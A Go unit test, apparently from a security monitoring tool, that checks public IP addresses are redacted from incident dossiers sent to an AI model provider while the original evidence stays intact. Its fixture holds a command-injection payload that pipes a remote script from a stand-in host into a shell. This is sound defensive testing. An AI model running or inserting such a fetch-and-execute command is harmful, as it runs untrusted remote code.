package brain

import (
	"strings"
	"testing"

	"github.com/rahuljoshua77/tameng/internal/core"
)

// The dashboard shows the address that a payload calls. What is sent to the
// provider of a model does not have it, and what the model quotes from the data
// is still in the data.
func TestTheDossierHasNoPublicAddress(t *testing.T) {
	in := &Incident{Methods: map[string]int{}, Routes: map[string]int{"GET /proxy/198.51.100.77": 2, "GET /proxy/198.51.100.78": 1, "GET /home": 5}}
	in.Findings = []*Finding{{Rule: "cmdi.pipe", Method: "cmdi", Family: core.FamSignature, Confidence: .9, Where: "query:q", Evidence: "curl http://198.51.100.77/x.sh | sh http://10.0.0.5/", Count: 1}}
	d := in.dossier()
	if got, want := d.Evidence[0].Text, "curl http://[IP]/x.sh | sh http://10.0.0.5/"; got != want {
		t.Errorf("the model gets %q, want %q", got, want)
	}
	if !strings.Contains(in.Findings[0].Evidence, "198.51.100.77") {
		t.Errorf("the evidence of the incident lost the address: %q", in.Findings[0].Evidence)
	}
	for route := range d.Routes {
		if strings.Contains(route, "198.51.100") {
			t.Errorf("the route %q has an address", route)
		}
	}
	if d.Routes["GET /proxy/[IP]"] != 3 || d.Routes["GET /home"] != 5 {
		t.Errorf("%v", d.Routes)
	}
	if _, ok := in.Routes["GET /proxy/198.51.100.77"]; !ok {
		t.Error("the routes of the incident were changed")
	}
}
